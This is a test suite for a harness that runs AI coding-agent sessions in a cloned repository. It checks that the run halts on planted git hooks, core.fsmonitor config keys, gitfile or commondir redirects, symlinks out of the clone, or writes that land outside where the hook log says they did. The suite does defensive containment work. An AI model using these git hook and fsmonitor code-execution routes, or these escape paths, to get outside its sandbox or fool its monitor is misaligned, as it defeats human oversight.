    await expectHalt(d, out, 'git', 'commondir');
    assert.ok(!fs.existsSync(marker), 'a later run ran git over the planted .git');
  } finally {
    rmrf(d.base);
  }
});

it('T20 .git: a gitfile in place of .git, a config key, or a hook halts the run', async () => {
  const cases = [
    (d) => ({ renames: [[path.join(d.root, '.git'), path.join(d.base, 'moved-git')]], writeFiles: { [path.join(d.root, '.git')]: `gitdir: ${path.join(d.base, 'moved-git')}\n` }, needle: 'is a file' }),
    (d) => ({ appendFiles: { [path.join(d.root, '.git', 'config')]: '[core]\n\tfsmonitor = /tmp/x\n' }, needle: 'core.fsmonitor' }),
    (d) => ({ writeFiles: { [path.join(d.root, '.git', 'hooks', 'post-commit')]: '#!/bin/sh\ntouch /tmp/x\n' }, needle: 'post-commit' }),
  ];
  for (const make of cases) {
    const d = driverSetup([], { slices: [S('a')] });
    try {
      const { needle, ...step } = make(d);
      fs.writeFileSync(d.opts.env.TURBO_FAKE, JSON.stringify([{ ...step, result: R('done', 'a') }, { result: R('nothing', null) }]));
      await expectHalt(d, await turbo.run(d.opts), 'git', needle);
    } finally {
      rmrf(d.base);
    }
  }
});

it('T20 .git: a clean TURBO clone passes; its config is read without git', () => {
  const base = fs.realpathSync(tmpDir());
  try {
    const src = path.join(base, 'src');
    fs.mkdirSync(src);
    gitIn(src, ['init', '-q', '-b', 'work']);
    fs.writeFileSync(path.join(src, 'f.txt'), 'f\n');
    gitIn(src, ['add', 'f.txt']);
    gitIn(src, ['commit', '-q', '-m', 'base']);
    gitIn(src, ['branch', 'output-1']);
    const dest = path.join(base, 'clone');
    turbo.cloneRepo({ source: src, dest, branch: 'work', claudeHome: path.join(base, 'ch') });
    const g = watch.gitSetup(dest);
    assert.deepStrictEqual(g.findings, [], 'a clone cloneRepo made fails its own check');
    assert.strictEqual(g.source, fs.realpathSync(src));
    assert.ok(g.digest, 'no digest of config, hooks and info');
  } finally {
    rmrf(base);
  }
});

it('T20 links: a link in the clone to outside it halts the run; the links the clone is made with pass', async () => {
  const d = driverSetup([], { slices: [S('a')] });
  try {
    const out = path.join(d.base, 'outside-target');
    fs.mkdirSync(out);
    fs.writeFileSync(d.opts.env.TURBO_FAKE, JSON.stringify([{ links: { [path.join(d.root, 'swap')]: out }, result: R('done', 'a') }, { result: R('nothing', null) }]));
    await expectHalt(d, await turbo.run(d.opts), 'links', 'swap');
  } finally {
    rmrf(d.base);
  }
  const base = fs.realpathSync(tmpDir());
  try {
    const root = path.join(base, 'clone');
    fs.mkdirSync(path.join(root, 'docs'), { recursive: true });
    fs.mkdirSync(path.join(base, 'nm'));
    fs.symlinkSync(path.join(base, 'nm'), path.join(root, 'node_modules'));
    fs.symlinkSync(path.join(base, 'rules.md'), path.join(root, 'CLAUDE.md'));
    fs.symlinkSync('inside.txt', path.join(root, 'docs', 'near'));
    const allowed = { node_modules: path.join(base, 'nm'), 'CLAUDE.md': path.join(base, 'rules.md') };
    assert.deepStrictEqual(watch.linkScan(root, allowed).findings, []);
    fs.unlinkSync(path.join(root, 'CLAUDE.md'));
    fs.symlinkSync(path.join(base, 'elsewhere'), path.join(root, 'CLAUDE.md'));
    assert.strictEqual(watch.linkScan(root, allowed).findings.length, 1, 'a made link pointed somewhere new passed');
  } finally {
    rmrf(base);
  }
});

it('T20 driver: refuses to start over a planted .git or an outside link, and runs its own git with the git dir pinned', async () => {
  const d = driverSetup([{ result: R('nothing', null) }], { slices: [] });
  try {
    fs.writeFileSync(path.join(d.root, '.git', 'commondir'), `${d.base}\n`);
    await assert.rejects(() => turbo.run(d.opts), /commondir/);
    fs.unlinkSync(path.join(d.root, '.git', 'commondir'));
    fs.symlinkSync(d.base, path.join(d.root, 'up'));
    await assert.rejects(() => turbo.run(d.opts), /up is a link/);
    assert.ok(!d.called(0), 'a session ran');
  } finally {
    rmrf(d.base);
  }
  const e = turbo.pinnedGitEnv('/c', { PATH: '/bin', GIT_DIR: '/evil', GIT_CONFIG_GLOBAL: '/x' });
  assert.deepStrictEqual([e.GIT_DIR, e.GIT_COMMON_DIR, e.GIT_WORK_TREE, e.GIT_CONFIG_NOSYSTEM, e.GIT_CONFIG_GLOBAL, e.PATH], ['/c/.git', '/c/.git', '/c', '1', undefined, '/bin']);
  const pairs = Object.fromEntries([0, 1].map((i) => [e[`GIT_CONFIG_KEY_${i}`], e[`GIT_CONFIG_VALUE_${i}`]]));
  assert.deepStrictEqual(pairs, { 'core.hooksPath': '/dev/null', 'core.fsmonitor': 'false' });
});

it('T19 tripwire: the default list names the files that run code as O, and none of the clone', () => {
  const home = '/U/o';
  const list = watch.tripwirePaths({ home, live: '/U/o/tools/orunmila', claudeProjects: [] });
  const has = (p) => list.some((e) => (typeof e === 'string' ? e : e.json) === p);
  for (const p of ['.zshrc', '.zprofile', '.bashrc', '.gitconfig', '.claude/settings.json', '.claude/skills', 'Library/LaunchAgents', '.claude.json', 'tools/orunmila/.git/config', 'tools/orunmila/.git/hooks'])
    assert.ok(has(path.join(home, p)), `the tripwire does not cover ${p}`);
  assert.ok(!has(path.join(home, '.claude', 'plugins')), 'Claude Code rewrites plugins/ itself: it would halt every run');
});


const glove = (p, diff = '--- a\n+++ b\n@@ -0,0 +1 @@\n+x') => ({ session_id: '$SELF', type: 'file_write', source: 'hook', path: p, diff });
const disk = (p) => ({ session_id: null, type: 'file_write', source: 'fs-sentinel', path: p });

it('T21 join: a Glove write with no Sentinel row on the clone halts the run (the write landed elsewhere)', async () => {
  const d = driverSetup([], { slices: [S('a')], join: true });
  try {
    const raced = path.join(d.root, 'src', 'raced.js');
    fs.writeFileSync(d.opts.env.TURBO_FAKE, JSON.stringify([{ writeFiles: { [path.join(d.base, 'elsewhere', 'raced.js')]: 'x\n' }, appendLog: [glove(raced)], result: R('done', 'a') }, { result: R('nothing', null) }]));
    const out = await turbo.run(d.opts);
    await expectHalt(d, out, 'join', raced);
    assert.ok(fs.readFileSync(path.join(out.runDir, 'summary.md'), 'utf8').includes('Every write in the run is in both records: **refuted**'));
  } finally {
    rmrf(d.base);
  }
});

it('T21 join: a Glove write outside the clone and TURBO_HOME halts the run', async () => {
  const d = driverSetup([], { slices: [S('a')], join: true });
  try {
    const away = path.join(d.base, 'away.txt');
    fs.writeFileSync(d.opts.env.TURBO_FAKE, JSON.stringify([{ appendLog: [glove(away)], result: R('done', 'a') }, { result: R('nothing', null) }]));
    await expectHalt(d, await turbo.run(d.opts), 'join', 'outside the clone');
  } finally {
    rmrf(d.base);
  }
});

it('T21 join: paired writes and a write that changed nothing pass; the declarations say confirmed, with counts', async () => {
  const d = driverSetup([], { slices: [], join: true, maxSessions: 1 });
  try {
    const a = path.join(d.root, 'a.txt');
    const same = path.join(d.root, 'same.txt');
    fs.writeFileSync(d.opts.env.TURBO_FAKE, JSON.stringify([{ appendLog: [glove(a), disk(a), glove(same, '')], result: R('nothing', null) }]));
    const out = await turbo.run(d.opts);
    assert.strictEqual(out.stopReason, 'max-sessions', JSON.stringify(out.sessions[0].findings));
    assert.deepStrictEqual(out.sessions[0].checks.join, { writes: 2, paired: 1, unchanged: 1 });
    const summary = fs.readFileSync(path.join(out.runDir, 'summary.md'), 'utf8');
    for (const line of ['Every write in the run is in both records: **confirmed**', "The clone's .git held in every session: **confirmed**", 'No link in the clone points outside it, except the ones it was made with: **confirmed**'])
      assert.ok(summary.includes(line), `the summary lacks: ${line}\n${summary}`);
    // No outside root and no Sentinel in this test: that declaration cannot be confirmed.
    assert.ok(summary.includes('No file outside the clone was written in the run: **unproven**'), summary);
  } finally {
    rmrf(d.base);
  }
});

it('T21 declarations: with no Sentinel on the clone, "every write is in both records" is unproven, never confirmed', async () => {
  const d = driverSetup([{ result: R('nothing', null) }], { slices: [], maxSessions: 1 });
  try {
    const out = await turbo.run(d.opts);
    const summary = fs.readFileSync(path.join(out.runDir, 'summary.md'), 'utf8');
    assert.ok(summary.includes('Every write in the run is in both records: **unproven**'), summary);
  } finally {
    rmrf(d.base);
  }
});

it('T21 end to end, with real Sentinels: a write whose Glove row names the clone but which lands elsewhere halts the run; honest writes pass', async () => {
  const run1 = async (raced) => {
    const d = driverSetup([], { slices: [S('a')], sentinel: true, sentinelBin: ORUNMILA_BIN, settleMs: 1500, maxSessions: 1 });
    const honest = path.join(d.root, 'src', 'honest.js');
    const named = path.join(d.root, 'src', 'raced.js');
    const steps = [
      {
        writeFiles: { [honest]: 'honest\n', ...(raced ? { [path.join(d.base, 'elsewhere', 'raced.js')]: 'raced\n' } : {}) },
        appendLog: [glove(honest), ...(raced ? [glove(named)] : [])],
        result: R('done', 'a'),
      },
      { result: R('nothing', null) },
    ];
    fs.writeFileSync(d.opts.env.TURBO_FAKE, JSON.stringify(steps));
    return { d, out: await turbo.run(d.opts), honest, named };
  };
  const clean = await run1(false);
  try {
    assert.strictEqual(clean.out.stopReason, 'max-sessions', JSON.stringify(clean.out.sessions[0].findings));
    assert.deepStrictEqual(clean.out.sessions[0].checks.join, { writes: 1, paired: 1, unchanged: 0 });
  } finally {
    rmrf(clean.d.base);
  }
  const bad = await run1(true);
  try {
    await expectHalt(bad.d, bad.out, 'join', bad.named);
    const halt = JSON.parse(fs.readFileSync(path.join(bad.d.home, 'driver', 'HALT.json'), 'utf8'));
    assert.ok(!halt.findings.some((f) => f.detail.includes(bad.honest)), 'the honest write, which the Sentinel saw, was a finding');
  } finally {
    rmrf(bad.d.base);
  }
});

runAll('turbo');
